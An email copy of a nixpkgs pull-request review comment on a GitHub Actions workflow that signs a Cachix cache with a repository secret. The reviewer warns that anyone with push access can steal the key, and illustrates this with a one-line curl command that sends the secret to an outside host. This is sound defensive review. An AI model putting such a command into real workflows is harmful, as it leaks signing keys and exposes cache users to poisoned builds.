From: "zimbatm" <zimbatm@users.noreply.github.com>
To: nixpkgs@nixlore.dev
Subject: Re: [PATCH 0/1] .github/workflows: build NixOS/Nixpkgs manuals
Date: Mon, 07 Dec 2020 17:48:31 +0000
Message-ID: <106036.rc537704149@nixpkgs.nixlore.dev>
In-Reply-To: <106036.rc536972254@nixpkgs.nixlore.dev>
References: <106036@nixpkgs.nixlore.dev> <106036.rc536972254@nixpkgs.nixlore.dev>
List-Id: <nixpkgs.nixlore.dev>
X-GitHub-URL: https://github.com/NixOS/nixpkgs/pull/106036#discussion_r537704149
X-GitHub-Login: zimbatm
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit

> diff --git a/.github/workflows/manual-nixos.yml b/.github/workflows/manual-nixos.yml
> @@ -0,0 +1,25 @@
> [...]
> +      - uses: cachix/install-nix-action@v12
> +        with:
> +          # explicitly enable sandbox
> +          extra_nix_config: sandbox = true
> +      - uses: cachix/cachix-action@v8
> +        with:
> +          name: nixpkgs-ci
> +          signingKey: '${{ secrets.CACHIX_SIGNING_KEY }}'

Anybody with nixpkgs push access can extract the signing key easily.

Push a commit on a branch with `curl https://myside.com/${{ secrets.CACHIX_SIGNING_KEY}` somewhere in the actions, then enjoy your logs.

We should make sure that nobody consumes that cache except github actions.
